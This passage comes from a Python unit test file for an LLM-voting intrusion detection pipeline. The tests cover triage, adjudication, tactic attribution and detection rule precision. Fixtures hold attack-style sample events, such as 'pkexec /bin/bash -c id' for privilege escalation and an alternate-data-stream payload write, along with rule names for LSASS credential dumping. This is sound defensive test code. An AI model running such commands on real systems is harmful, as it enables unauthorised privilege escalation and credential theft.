                ok=True,
                data={"action": "verdict", "verdict": "benign", "confirmed_clusters": [], "confidence": 0.85},
                response=LLMResponse("{}", mdl, "none", 10, 10, 0.001),
                model=mdl,
                cost_cny=0.001,
            )

        with mock.patch.object(st_sp.router, "call_structured", side_effect=_vote_1v1):
            adjudicate_node(st_sp)
        self.assertEqual(st_sp.mode, "adjudicator_benign")
        self.assertEqual(st_sp.adjudicate_meta.get("adjudicator"), "vote_benign")
        self.assertTrue(st_sp.adjudicate_meta.get("adjudicator_tiebreak"))

        g_nb = ScenarioEntityGraph("newbin-v24")
        g_nb.events["nb-anc"] = _ev("nb-anc", host="app-01", ts=1000.0, image_path="/tmp/a")
        g_nb.events["nb-c1"] = _ev("nb-c1", host="app-01", ts=1010.0, image_path="/usr/local/bin/drop1")
        g_nb.events["nb-c2"] = _ev("nb-c2", host="app-01", ts=1015.0, image_path="/usr/local/bin/drop2")
        g_nb.rule_hits_by_id["nb-anc"] = [CandidateHit("nb-anc", "universal_rules", "EXEC_TEMP_SHM_BINARY", 0.90, ("TA0002",), "a")]
        g_nb.novel_image_ids.update({"nb-c1", "nb-c2"})
        g_nb.procs = {
            "app-01:anc": ProcessNode(key="app-01:anc", host="app-01", image="/tmp/a", create_ids=["nb-anc"]),
            "app-01:n1": ProcessNode(key="app-01:n1", host="app-01", image="/usr/local/bin/drop1", create_ids=["nb-c1"], has_novel_image=True),
            "app-01:n2": ProcessNode(key="app-01:n2", host="app-01", image="/usr/local/bin/drop2", create_ids=["nb-c2"], has_novel_image=True),
        }
        c_nb_anc = EntityCluster(
            cluster_id="C001",
            hosts=["app-01"],
            start_ts=1000.0,
            end_ts=1005.0,
            score=7.0,
            process_keys=["app-01:anc"],
            event_ids=["nb-anc"],
            core_witness_ids=["nb-anc"],
            max_rule_score=0.90,
        )
        c_nb_comp = EntityCluster(
            cluster_id="C002",
            hosts=["app-01"],
            start_ts=1010.0,
            end_ts=1020.0,
            score=4.5,
            process_keys=["app-01:n1", "app-01:n2"],
            event_ids=["nb-c1", "nb-c2"],
            core_witness_ids=["nb-c1", "nb-c2"],
            has_novel_image=True,
        )
        g_nb.clusters = [c_nb_anc, c_nb_comp]
        g_nb.cluster_by_id = {"C001": c_nb_anc, "C002": c_nb_comp}
        st_nb_zero = _make_state(g_nb, [c_nb_anc, c_nb_comp], tier=1, rem_budget=0.80)
        st_nb_zero.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c_nb_anc], confidence=0.90)
        with mock.patch.object(st_nb_zero.router, "call_structured", return_value=adj_res):
            adjudicate_node(st_nb_zero)
        self.assertEqual([c.cluster_id for c in st_nb_zero.final_clusters], ["C001"])

        adj_res_both = StructuredCallResult(
            ok=True,
            data={"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001", "C002"], "confidence": 0.90},
            response=LLMResponse("{}", "deepseek-v4.1-flash", "low", 10, 10, 0.001),
            model="deepseek-v4.1-flash",
            cost_cny=0.001,
        )
        st_nb_one = _make_state(g_nb, [c_nb_anc, c_nb_comp], tier=1, rem_budget=0.80)
        st_nb_one.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c_nb_anc], confidence=0.90)

        def _nb_one_vote(**kwargs: Any) -> StructuredCallResult:
            if kwargs.get("model") == "deepseek-v4.1-flash":
                return adj_res_both
            return adj_res

        with mock.patch.object(st_nb_one.router, "call_structured", side_effect=_nb_one_vote):
            adjudicate_node(st_nb_one)
        self.assertEqual([c.cluster_id for c in st_nb_one.final_clusters], ["C001", "C002"])

    def test_pillar6_vote_driven_ta_calibration_and_panel(self) -> None:
        evs = {
            "v_hi1": _ev("v_hi1", source_type="ecar", event_type="eCAR:PROCESS:CREATE", host="h1", ts=100.0, proc_pid="10", image_path="/tmp/a"),
            "v_mir": _ev("v_mir", source_type="sysmon", event_type="Sysmon:1", host="h1", ts=101.0, proc_pid="10", image_path="/tmp/a"),
            "v_hi2": _ev("v_hi2", source_type="sysmon", event_type="Sysmon:1", host="h1", ts=200.0, proc_pid="11", image_path="/tmp/b"),
            "v_hi3": _ev("v_hi3", source_type="auditd", event_type="auditd:EXECVE", host="h1", ts=300.0, proc_pid="12", image_path="/tmp/c"),
            "v_low_cross": _ev("v_low_cross", source_type="win_security", event_type="WinSec:4688", host="h2", ts=600.0, proc_pid="20", image_path="/tmp/d"),
            "r_zero": _ev("r_zero", source_type="sysmon", event_type="Sysmon:13", host="h3", ts=900.0, proc_pid="30", image_path="/tmp/e"),
        }
        hits = {
            "r_zero": [CandidateHit("r_zero", "universal_rules", "EXEC_TEMP_SHM_BINARY", 0.90, ("TA0002",), "rule")],
        }
        p2c = {
            "v_hi1": "C001",
            "v_mir": "C001",
            "v_hi2": "C001",
            "v_hi3": "C001",
            "v_low_cross": "C002",
            "r_zero": "C003",
        }
        picked_vote = select_diverse_evidence(
            ["v_hi1", "v_mir", "v_hi2", "v_hi3", "v_low_cross", "r_zero"],
            events_by_id=evs,
            anchor_ids={"r_zero"},
            pid_to_cluster=p2c,
            rule_hits_by_id=hits,
            ta="TA0002",
            limit=3,
            vote_counts={"v_hi1": 5, "v_mir": 5, "v_hi2": 5, "v_hi3": 4, "v_low_cross": 1, "r_zero": 0},
            vote_scores={"v_hi1": 15.0, "v_mir": 14.0, "v_hi2": 12.0, "v_hi3": 10.0, "v_low_cross": 1.0, "r_zero": 0.0},
        )
        self.assertEqual(picked_vote[0], "v_hi1")
        self.assertNotIn("v_mir", picked_vote)
        self.assertNotIn("r_zero", picked_vote)
        self.assertNotIn("v_low_cross", picked_vote)
        self.assertEqual(set(picked_vote), {"v_hi1", "v_hi2", "v_hi3"})

        picked_ortho = select_diverse_evidence(
            ["v_hi1", "v_hi2", "v_hi3", "v_low_cross"],
            events_by_id=evs,
            pid_to_cluster=p2c,
            rule_hits_by_id=hits,
            ta="TA0002",
            limit=3,
            vote_counts={"v_hi1": 5, "v_hi2": 4, "v_hi3": 4, "v_low_cross": 2},
            vote_scores={"v_hi1": 15.0, "v_hi2": 12.0, "v_hi3": 10.0, "v_low_cross": 5.0},
        )
        self.assertEqual(picked_ortho[0], "v_hi1")
        self.assertIn("v_low_cross", picked_ortho)

        voted_iso = aggregate_voted_tactics(
            [
                [{"ta": "TA0002", "confidence": 0.92, "evidence_aliases": ["E1", "E2", "E3"]}],
                [{"ta": "TA0002", "confidence": 0.91, "evidence_aliases": ["E1", "E2", "E3"]}],
                [{"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1", "E2", "E3"]}],
            ],
            alias_to_pid={"E1": "v_hi1", "E2": "v_hi2", "E3": "v_hi3", "E4": "r_zero"},
            confirmed_ids=["v_hi1", "v_hi2", "v_hi3", "r_zero"],
            events_by_id=evs,
            rule_hits_by_id=hits,
            pid_to_cluster=p2c,
            ta_evidence_limit=3,
        )
        self.assertEqual(set(voted_iso["TA0002"]), {"v_hi1", "v_hi2", "v_hi3"})
        self.assertNotIn("r_zero", voted_iso["TA0002"])

        bf_out: dict[str, list[str]] = {}
        bf_hits = {
            "v_hi1": [CandidateHit("v_hi1", "universal_rules", "PERSIST_REGISTRY_RUN", 0.88, ("TA0003",), "run")],
            "v_hi2": [CandidateHit("v_hi2", "universal_rules", "CRED_DUMP_AND_LSASS", 0.95, ("TA0006",), "lsass")],
            "v_hi3": [CandidateHit("v_hi3", "universal_rules", "IMPAIR_DEFENSES_OR_LOGGING", 0.93, ("TA0112",), "impair")],
        }
        _backfill_strong_anchor_tactics(
            bf_out,
            confirmed_ids=["v_hi1", "v_hi2", "v_hi3"],
            events_by_id=evs,
            rule_hits_by_id=bf_hits,
            semantic_pool={},
            ta_evidence_limit=3,
            llm_zero_vote_tas={"TA0003", "TA0006"},
            llm_low_vote_tas={"TA0003", "TA0112"},
        )
        self.assertNotIn("TA0003", bf_out)
        self.assertIn("TA0006", bf_out)
        self.assertIn("TA0112", bf_out)

        g_draft = ScenarioEntityGraph("draft-v24")
        g_draft.events["live-1"] = _ev("live-1", host="wks-01", ts=100.0, image_path="/tmp/a")
        g_draft.events["dead-2"] = _ev("dead-2", host="wks-01", ts=110.0, image_path="/tmp/b")
        basket_d = EvidenceBasket(g_draft)
        al_live = basket_d.register_event("live-1")
        al_dead = basket_d.register_event("dead-2")
        msgs_draft = build_ta_specialist_messages(
            graph=g_draft,
            basket=basket_d,
            confirmed_ids=["live-1"],
            attack_summary="live chain",
            pid_to_clusters={"live-1": ["C001"]},
            draft_tactics=[
                {"ta": "TA0002", "confidence": 0.90, "evidence_aliases": [al_live, al_dead]},
                {"ta": "TA0003", "confidence": 0.90, "evidence_aliases": [al_dead]},
            ],
            include_draft=True,
        )
        body_draft = msgs_draft[1]["content"]
        self.assertNotIn("cand_tactics=", body_draft)
        self.assertIn(f"TA0002(0.90:{al_live})", body_draft)
        self.assertNotIn(al_dead, body_draft)
        self.assertNotIn("TA0003(", body_draft)

        c_ta = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=100.0,
            end_ts=105.0,
            score=7.0,
            event_ids=["live-1"],
            core_witness_ids=["live-1"],
            max_rule_score=0.90,
        )
        g_draft.clusters = [c_ta]
        g_draft.cluster_by_id = {"C001": c_ta}
        st_ta = _make_state(g_draft, [c_ta], tier=1, rem_budget=0.80)
        st_ta.final_confirmed_ids = ["live-1"]
        st_ta.proposal = InvestigationProposal(verdict="attack", confirmed_clusters=[c_ta], attack_summary="live")
        picked_ta_models: list[str] = []

        def _fake_ta_call(**kwargs: Any) -> StructuredCallResult:
            mdl = str(kwargs.get("model") or "")
            picked_ta_models.append(mdl)
            return StructuredCallResult(
                ok=True,
                data={"tactics": [{"ta": "TA0002", "confidence": 0.90, "evidence_aliases": [al_live]}]},
                response=LLMResponse("{}", mdl, "low", 10, 10, 0.001),
                model=mdl,
                cost_cny=0.001,
            )

        assert st_ta.router is not None
        with mock.patch.object(st_ta.router, "call_structured", side_effect=_fake_ta_call):
            ta_attribute_node(st_ta)
        self.assertEqual(len(picked_ta_models), 5)
        self.assertLessEqual(picked_ta_models.count("glm-5.3"), 1)
        self.assertEqual(picked_ta_models.count("hy4"), 2)
        self.assertTrue(any(m.startswith("deepseek") for m in picked_ta_models))
        self.assertTrue(any(m.startswith("glm-") for m in picked_ta_models))
        self.assertTrue(any(m.startswith("hy4") for m in picked_ta_models))

        large_msgs = [{"role": "user", "content": "x" * 60000}]
        fitted_dup, _ = st_ta.router.fit_panel_to_budget(
            "ta_specialist",
            ["deepseek-v4.1-flash", "glm-5.3", "hy4", "deepseek-v4.1-flash", "hy4"],
            [large_msgs] * 5,
            budget_cny=0.45,
        )
        self.assertIn("glm-5.3", fitted_dup)
        self.assertEqual(fitted_dup.count("hy4"), 1)
        self.assertIn("hy4-flash", fitted_dup)

        ev_sem_only = _ev(
            "sem-only-1",
            event_type="eCAR:PROCESS:CREATE",
            host="wks-01",
            ts=100.0,
            image_path="C:\\Windows\\System32\\whoami.exe",
            command_line="whoami /all",
        )
        same_fam_tas = aggregate_voted_tactics(
            [
                [{"ta": "TA0007", "confidence": 0.88, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0007", "confidence": 0.88, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0007", "confidence": 0.88, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1"]}],
            ],
            alias_to_pid={"E1": "sem-only-1"},
            confirmed_ids=["sem-only-1"],
            events_by_id={"sem-only-1": ev_sem_only},
            rule_hits_by_id={},
            sample_families=["deepseek", "deepseek", "deepseek", "hy4"],
        )
        self.assertNotIn("TA0007", same_fam_tas)
        cross_fam_tas = aggregate_voted_tactics(
            [
                [{"ta": "TA0007", "confidence": 0.88, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0007", "confidence": 0.88, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0007", "confidence": 0.88, "evidence_aliases": ["E1"]}],
                [{"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1"]}],
            ],
            alias_to_pid={"E1": "sem-only-1"},
            confirmed_ids=["sem-only-1"],
            events_by_id={"sem-only-1": ev_sem_only},
            rule_hits_by_id={},
            sample_families=["deepseek", "deepseek", "hy4", "glm"],
        )
        self.assertIn("TA0007", cross_fam_tas)

    def test_universal_guardrails_and_rule_precision(self) -> None:
        ev_normal_s15 = _ev(
            "s15-norm",
            event_type="Sysmon:15",
            target_path="C:\\Users\\alice\\Downloads\\installer.exe",
        )
        self.assertEqual(evaluate_universal_rules(ev_normal_s15), [])

        ev_zone_s15 = _ev(
            "s15-zone",
            event_type="Sysmon:15",
            target_path="C:\\Users\\alice\\Downloads\\installer.exe:Zone.Identifier",
            extra={"Contents": "[ZoneTransfer]\r\nZoneId=3"},
        )
        self.assertEqual(evaluate_universal_rules(ev_zone_s15), [])

        ev_ads_s15 = _ev(
            "s15-ads",
            event_type="Sysmon:15",
            target_path="C:\\Users\\alice\\notes.txt:payload.exe",
            extra={"Contents": "MZ..."},
        )
        ads_hits = evaluate_universal_rules(ev_ads_s15)
        self.assertTrue(any(h.rule_id == "EVASION_ADS_PAYLOAD_WRITE" for h in ads_hits))

        ev_pk_benign = _ev(
            "pk-benign",
            event_type="eCAR:PROCESS:CREATE",
            image_path="/usr/bin/pkexec",
            command_line="pkexec /usr/bin/my-android-helper --check",
        )
        self.assertFalse(
            any(h.rule_id == "PRIV_LINUX_GTFOBINS_OR_PKEXEC" for h in evaluate_universal_rules(ev_pk_benign))
        )
        ev_pk_attack = _ev(
            "pk-atk",
            event_type="eCAR:PROCESS:CREATE",
            image_path="/usr/bin/pkexec",
            command_line="pkexec /bin/bash -c id",
        )
        self.assertTrue(
            any(h.rule_id == "PRIV_LINUX_GTFOBINS_OR_PKEXEC" for h in evaluate_universal_rules(ev_pk_attack))
        )

        ev_reg_empty = _ev(
            "reg-empty",
            event_type="Sysmon:13",
            image_path="C:\\Tools\\cfg.exe",
            target_path="HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell",
            extra={"Details": ""},
        )
        self.assertEqual(evaluate_universal_rules(ev_reg_empty), [])
        self.assertIn("PERSIST_REGISTRY_HIJACK", BG_SUPPRESSIBLE_RULES)

        g_ov = ScenarioEntityGraph("triage-benign-override")
        e1 = _ev("ov-1", host="wks-01", ts=100.0, image_path="C:\\Tools\\util.exe")
        g_ov.events["ov-1"] = e1
        c1 = EntityCluster(
            cluster_id="C001",
            hosts=["wks-01"],
            start_ts=100.0,
            end_ts=105.0,
            score=5.0,
            event_ids=["ov-1"],
            core_witness_ids=["ov-1"],
            max_rule_score=0.85,
        )
        g_ov.clusters = [c1]
        g_ov.cluster_by_id = {"C001": c1}
        st_ov = _make_state(g_ov, [c1], tier=1, rem_budget=0.90)
        st_ov.triage = TriageOutcome(
            status="benign_strong_check",
            attack_votes=0,
            benign_votes=4,
            total_valid=4,
        )
        st_ov.proposal = InvestigationProposal(
            verdict="attack",
            confirmed_clusters=[c1],
            attack_summary="weak escalation",
            confidence=0.72,
        )
        trig = _detect_challenge_trigger(st_ov)
        self.assertIn("triage_benign_override", trig)

        chal_models: list[str] = []
        chal_prompts: list[str] = []

        def _fake_chal(**kwargs: Any) -> StructuredCallResult:
            mdl = str(kwargs.get("model") or "")
            chal_models.append(mdl)
            msgs = kwargs.get("messages") or []
            if len(msgs) >= 2:
                chal_prompts.append(str(msgs[1].get("content") or ""))
            return StructuredCallResult(
                ok=True,
                data={"action": "challenge", "verdict": "benign", "confirmed_clusters": [], "objections": ["routine admin"]},
                response=LLMResponse("{}", mdl, "low", 10, 10, 0.001),
                model=mdl,
                cost_cny=0.001,
            )

        assert st_ov.router is not None
        with mock.patch.object(st_ov.router, "call_structured", side_effect=_fake_chal):
            challenge_node(st_ov)
        self.assertEqual(chal_models, ["glm-5.3"])
        self.assertTrue(any("0/4 attack (4 benign)" in p for p in chal_prompts))

        adj_prompts: list[str] = []
        adj_seq = [
            {"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.80},
            {"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.80},
            {"action": "verdict", "verdict": "benign", "confirmed_clusters": [], "confidence": 0.85},
            {"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.80},
        ]
        adj_idx = {"i": 0}

        def _fake_adj(**kwargs: Any) -> StructuredCallResult:
            mdl = str(kwargs.get("model") or "")
            msgs = kwargs.get("messages") or []
            if len(msgs) >= 2:
                adj_prompts.append(str(msgs[1].get("content") or ""))
            idx = adj_idx["i"]
            adj_idx["i"] += 1
            payload = adj_seq[idx] if idx < len(adj_seq) else adj_seq[-1]
            return StructuredCallResult(
                ok=True,
                data=payload,
                response=LLMResponse("{}", mdl, "low", 10, 10, 0.001),
                model=mdl,
                cost_cny=0.001,
            )

        with mock.patch.object(st_ov.router, "call_structured", side_effect=_fake_adj):
            adjudicate_node(st_ov)
        self.assertTrue(any("0/4 attack (4 benign)" in p for p in adj_prompts))
        self.assertEqual(st_ov.mode, "adjudicator_benign")

        st_tri = _make_state(g_ov, [c1], tier=1, rem_budget=0.90)
        st_tri.strong_signal_clusters = [c1]
        st_tri.deterministic_clusters = []

        def _fake_benign_triage(**kwargs: Any) -> StructuredCallResult:
            mdl = str(kwargs.get("model") or "")
            return StructuredCallResult(
                ok=True,
                data={"action": "triage", "verdict": "benign", "confirmed_clusters": [], "confidence": 0.90},
                response=LLMResponse("{}", mdl, "none", 10, 10, 0.001),
                model=mdl,
                cost_cny=0.001,
            )

        assert st_tri.router is not None
        with mock.patch.object(st_tri.router, "call_structured", side_effect=_fake_benign_triage):
            triage_node(st_tri)
        self.assertEqual(st_tri.triage.status, "benign")

        st_tri_det = _make_state(g_ov, [c1], tier=1, rem_budget=0.90)
        st_tri_det.strong_signal_clusters = [c1]
        st_tri_det.deterministic_clusters = [c1]
        assert st_tri_det.router is not None
        with mock.patch.object(st_tri_det.router, "call_structured", side_effect=_fake_benign_triage):
            triage_node(st_tri_det)
        self.assertEqual(st_tri_det.triage.status, "benign_strong_check")


if __name__ == "__main__":
    unittest.main()
